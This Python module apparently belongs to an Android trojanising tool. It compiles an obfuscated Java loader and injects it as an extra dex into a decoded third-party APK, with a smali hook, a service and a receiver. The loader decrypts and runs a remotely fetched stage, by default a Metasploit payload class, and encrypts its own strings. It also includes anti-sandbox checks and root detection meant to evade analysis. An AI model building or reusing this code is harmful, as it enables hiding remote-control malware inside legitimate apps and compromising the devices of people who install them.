"""Compile the injected loader and place it in the target APK.

The loader is ordinary Java. It is compiled with javac against android.jar,
renamed and repackaged by R8, then dropped into the decoded APK as an extra
dex next to the app's own classes. apktool carries stray `classesN.dex` files
through a rebuild, so the loader never has to be written in smali.

After R8 the entry point has a new name. The mapping is parsed back out so the
smali hook and the manifest can point at whatever R8 called it.
"""

from __future__ import annotations

import re
import shutil
from dataclasses import dataclass
from pathlib import Path

from . import crypto, java_templates as jt
from .errors import BuildError
from .toolchain import JavaTools, require_java_tools
from .util import run

_JAVA_FILES = (
    ("Core", jt.CORE_JAVA),
    ("Streams", jt.STREAMS_JAVA),
    ("Local", jt.LOCAL_JAVA),
    ("Crypt", jt.CRYPT_JAVA),
    ("S", jt.STRING_TABLE_JAVA),
    ("Guard", jt.GUARD_JAVA),
    ("Net", jt.NET_JAVA),
)

# R8 writes member lines in two shapes, depending on whether it mapped line
# numbers:
#     void start(android.content.Context) -> a
#     1:1:void start(android.content.Context):0 -> a
# The second one carries a line range on both sides of the signature, and is
# what R8 8.x emits by default. A parser that only knows the first shape finds
# a class with no members at all.
_METHOD_LINE = re.compile(
    r"^\s+(?:\d+:\d+:)?"
    r"(?:[\w.$\[\]]+\s+)?"
    r"([\w$<>]+)\((.*?)\)"
    r"(?::\d+(?::\d+)?)?"
    r"\s+->\s+(\S+)\s*$"
)
_FIELD_LINE = re.compile(r"^\s+[\w.$\[\]]+\s+([\w$<>]+)\s+->\s+(\S+)\s*$")
_CLASS_LINE = re.compile(r"^(\S+)\s+->\s+(\S+):\s*$")

# R8 marks a class it inlined away with this name instead of a real one.
_REMOVED_MARKER = "REMOVED"


@dataclass(frozen=True)
class PayloadEntry:
    """How the loader invokes whatever it just decrypted."""

    class_name: str = "com.metasploit.stage.Payload"
    method: str = "start"

    def __post_init__(self) -> None:
        if not self.class_name or "." not in self.class_name:
            raise BuildError(f"payload entry class looks wrong: {self.class_name!r}")
        if not self.method:
            raise BuildError("payload entry method is empty")

    @property
    def descriptor(self) -> str:
        return "L" + self.class_name.replace(".", "/") + ";"


@dataclass
class LoaderBuild:
    dex_name: str
    dex_size: int
    entry_class: str  # as it exists after R8
    entry_method: str
    service_class: str
    receiver_class: str
    obfuscated: bool
    renamed_classes: int = 0

    @property
    def entry_descriptor(self) -> str:
        return "L" + self.entry_class.replace(".", "/") + ";"

    def hook_line(self) -> str:
        return (
            f"    invoke-static {{p0}}, {self.entry_descriptor}"
            f"->{self.entry_method}(Landroid/content/Context;)V"
        )


def parse_mapping(path: Path) -> dict[str, dict]:
    """Parse an R8/ProGuard mapping.txt into {original: {renamed, members}}."""
    mapping: dict[str, dict] = {}
    current: dict | None = None
    for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
        if not line.strip() or line.lstrip().startswith("#"):
            continue
        class_match = _CLASS_LINE.match(line)
        if class_match:
            current = {"renamed": class_match.group(2), "members": {}}
            mapping[class_match.group(1)] = current
            continue
        if current is None or not line.startswith((" ", "\t")):
            continue
        method_match = _METHOD_LINE.match(line)
        if method_match:
            key = f"{method_match.group(1)}({method_match.group(2)})"
            current["members"][key] = method_match.group(3)
            continue
        field_match = _FIELD_LINE.match(line)
        if field_match:
            current["members"][field_match.group(1)] = field_match.group(2)
    return mapping


def build_string_table(
    identity,
    key: crypto.StageKey,
    entry: PayloadEntry,
    stage=None,
) -> list[str]:
    """Seal each loader literal individually, as hex for embedding."""
    from .stage import StageSource

    stage = stage or StageSource()
    values = [""] * jt.STRING_COUNT
    values[jt.S_THREAD] = identity.thread_name
    values[jt.S_CACHE_DIR] = identity.cache_dir
    values[jt.S_DEX_NAME] = identity.dex_name
    values[jt.S_PAYLOAD_CLASS] = entry.class_name
    values[jt.S_PAYLOAD_METHOD] = entry.method
    values[jt.S_ASSET] = identity.asset_path
    values[jt.S_USER_AGENT] = identity.user_agent
    # One blob for every sandbox-detection needle, split at runtime.
    values[jt.S_GUARD] = "\n".join(value for _, value in jt.GUARD_STRINGS)
    # "-" is not a URL and not 64 hex chars, so an empty list stays empty
    # after the loader's filter -- while still being sealable.
    values[jt.S_URLS] = "\n".join(stage.urls) or "-"
    values[jt.S_PINS] = "\n".join(stage.pins) or "-"
    return [crypto.seal(value.encode("utf-8"), key).hex() for value in values]


def _java_array(values: list[int]) -> str:
    return ", ".join(str(v) for v in values)


def _java_string_array(values: list[str]) -> str:
    if not values:
        return ""
    return ", ".join('"' + v.replace("\\", "\\\\").replace('"', '\\"') + '"' for v in values)


def write_sources(
    source_root: Path,
    identity,
    key: crypto.StageKey,
    entry: PayloadEntry,
    anti_sandbox,
    stage,
    obfuscate: bool,
    mapping_path: Path,
    app_package: str,
) -> tuple[list[Path], Path]:
    package_dir = source_root / Path(*identity.loader_package.split("."))
    package_dir.mkdir(parents=True, exist_ok=True)

    shards = crypto.shard_key(key.raw, app_package)
    table = build_string_table(identity, key, entry, stage)

    common = {
        "package": identity.loader_package,
        "entry": identity.entry_class,
        "service": identity.service_class,
        "receiver": identity.receiver_class,
        "s_thread": jt.S_THREAD,
        "s_cache_dir": jt.S_CACHE_DIR,
        "s_dex_name": jt.S_DEX_NAME,
        "s_payload_class": jt.S_PAYLOAD_CLASS,
        "s_payload_method": jt.S_PAYLOAD_METHOD,
        "s_asset": jt.S_ASSET,
        "s_user_agent": jt.S_USER_AGENT,
        "table": _java_string_array(table),
        "masked": _java_array(list(shards.masked)),
        "mask": _java_array(list(shards.mask)),
        "abort": "true" if anti_sandbox.mode == "abort" else "false",
        "delay": "true" if anti_sandbox.mode == "delay" else "false",
        "checks": str(anti_sandbox.checks),
        "wait_ms": str(anti_sandbox.delay_seconds * 1000),
        "jitter_ms": str(anti_sandbox.jitter_seconds * 1000),
        "s_urls": jt.S_URLS,
        "s_pins": jt.S_PINS,
        "timeout": str(stage.timeout_ms),
        "retries": str(stage.retries),
        "s_guard": jt.S_GUARD,
        "guard_count": str(len(jt.GUARD_STRINGS)),
        "guard_consts": "\n".join(
            f"    private static final int {name} = {index};"
            for index, (name, _) in enumerate(jt.GUARD_STRINGS)
        ),
        "su_first": str(next(i for i, (n, _) in enumerate(jt.GUARD_STRINGS) if n == "SUPERUSER_APK")),
        "su_last": str(len(jt.GUARD_STRINGS) - 1),
    }
    # Each guard constant is also usable as a bare $NAME index in the template.
    common.update({name: str(index) for index, (name, _) in enumerate(jt.GUARD_STRINGS)})

    written: list[Path] = []
    # A public class must live in a file named after it, and the entry class
    # name is randomized per build -- so the filename is not "Entry.java".
    for name, template in (
        (identity.entry_class, jt.ENTRY_JAVA),
        *((stem, template) for stem, template in _JAVA_FILES),
        (identity.service_class, jt.SERVICE_JAVA),
        (identity.receiver_class, jt.RECEIVER_JAVA),
    ):
        path = package_dir / f"{name}.java"
        path.write_text(jt.render(template, **common), encoding="utf-8")
        written.append(path)

    rules = jt.render(
        jt.PROGUARD_RULES,
        entry_fqn=identity.entry_fqn,
        service_fqn=identity.service_fqn,
        receiver_fqn=identity.receiver_fqn,
        r8_package=identity.loader_package,
        mapping_path=str(mapping_path),
    )
    rules_path = source_root / "loader.pro"
    rules_path.write_text(rules, encoding="utf-8")
    return written, rules_path


def _compile(
    tools: JavaTools,
    sources: list[Path],
    classes_dir: Path,
) -> None:
    """Compile the loader sources against android.jar.

    Source/target 8 is deliberate: d8 desugars language features for the
    minSdk, but the class file version has to stay at 52 so the dexer accepts
    it. Passing --min-api to javac would do nothing.
    """
    java_sources = [str(p) for p in sources if p.suffix == ".java"]
    classes_dir.mkdir(parents=True, exist_ok=True)
    run(
        [
            str(tools.javac),
            "-source",
            "8",
            "-target",
            "8",
            "-Xlint:-options",
            "-nowarn",
            "-encoding",
            "UTF-8",
            "-cp",
            str(tools.android_jar),
            "-d",
            str(classes_dir),
            *java_sources,
        ]
    )
    produced = list(classes_dir.rglob("*.class"))
    if not produced:
        raise BuildError("javac produced no class files for the loader")


def _to_dex(
    tools: JavaTools,
    classes_dir: Path,
    output_dir: Path,
    min_api: int,
    *,
    obfuscate: bool,
    rules_path: Path | None,
) -> Path:
    output_dir.mkdir(parents=True, exist_ok=True)
    class_files = [str(p) for p in classes_dir.rglob("*.class")]

    if obfuscate:
        if rules_path is None:
            raise BuildError("obfuscation requested without a ProGuard rules file")
        argv = tools.r8_command(
            [
                "--release",
                "--min-api",
                str(min_api),
                "--lib",
                str(tools.android_jar),
                "--pg-conf",
                str(rules_path),
                "--output",
                str(output_dir),
                *class_files,
            ]
        )
    else:
        argv = tools.d8_command(
            [
                "--release",
                "--min-api",
                str(min_api),
                "--lib",
                str(tools.android_jar),
                "--output",
                str(output_dir),
                *class_files,
            ]
        )

    run(argv)
    dex = output_dir / "classes.dex"
    if not dex.is_file():
        raise BuildError(f"dexer produced no classes.dex in {output_dir}")
    head = dex.read_bytes()[:8]
    if not head.startswith(b"dex\n"):
        raise BuildError(f"{dex} is not a valid dex file")
    return dex


def next_dex_name(decoded_dir: Path) -> str:
    """Pick the next free classesN.dex slot in the decoded APK."""
    smali_roots = [
        p
        for p in decoded_dir.iterdir()
        if p.is_dir() and (p.name == "smali" or p.name.startswith("smali_classes"))
    ]
    index = max(len(smali_roots) + 1, 2)
    while (decoded_dir / f"classes{index}.dex").exists():
        index += 1
    return f"classes{index}.dex"


def build_loader(
    decoded_dir: Path,
    identity,
    key: crypto.StageKey,
    entry: PayloadEntry,
    anti_sandbox,
    stage,
    workdir: Path,
    *,
    app_package: str,
    min_api: int = 21,
    obfuscate: bool = True,
    tools: JavaTools | None = None,
) -> LoaderBuild:
    """Compile the loader and install it as an extra dex in the decoded APK."""
    tools = tools or require_java_tools()

    source_root = workdir / "loader"
    if source_root.exists():
        shutil.rmtree(source_root)
    source_root.mkdir(parents=True, exist_ok=True)

    mapping_path = source_root / "mapping.txt"
    sources, rules_path = write_sources(
        source_root / "src",
        identity,
        key,
        entry,
        anti_sandbox,
        stage,
        obfuscate,
        mapping_path,
        app_package,
    )

    classes_dir = source_root / "classes"
    _compile(tools, sources, classes_dir)

    dex_output = source_root / "dex"
    dex = _to_dex(
        tools,
        classes_dir,
        dex_output,
        min_api,
        obfuscate=obfuscate,
        rules_path=rules_path,
    )

    entry_class = identity.entry_fqn
    entry_method = entry.method
    service_class = identity.service_fqn
    receiver_class = identity.receiver_fqn
    renamed = 0

    if obfuscate:
        mapping = parse_mapping(mapping_path) if mapping_path.is_file() else {}
        if not mapping:
            raise BuildError(
                "obfuscation was requested but R8 produced no mapping.txt",
                hint="check the R8 output for errors",
            )
        renamed = len(mapping)

        def renamed_class(original: str) -> str:
            record = mapping.get(original)
            if record is None:
                raise BuildError(
                    f"R8 dropped {original} from the loader",
                    hint="the keep rules in loader.pro did not hold",
                )
            renamed = record["renamed"]
            if _REMOVED_MARKER in renamed:
                raise BuildError(
                    f"R8 inlined {original} away entirely ({renamed})",
                    hint=(
                        "the class is reachable only from code R8 also removed; "
                        "check the -keep rules in loader.pro"
                    ),
                )
            return renamed

        entry_class = renamed_class(identity.entry_fqn)
        service_class = renamed_class(identity.service_fqn)
        receiver_class = renamed_class(identity.receiver_fqn)

        members = mapping[identity.entry_fqn]["members"]
        key_name = f"{entry.method}(android.content.Context)"
        if key_name not in members:
            raise BuildError(
                f"R8 mapping has no entry method {key_name}",
                hint=f"available: {sorted(members)}",
            )
        entry_method = members[key_name]

    dex_name = next_dex_name(decoded_dir)
    destination = decoded_dir / dex_name
    shutil.copyfile(dex, destination)

    return LoaderBuild(
        dex_name=dex_name,
        dex_size=destination.stat().st_size,
        entry_class=entry_class,
        entry_method=entry_method,
        service_class=service_class,
        receiver_class=receiver_class,
        obfuscated=obfuscate,
        renamed_classes=renamed,
    )
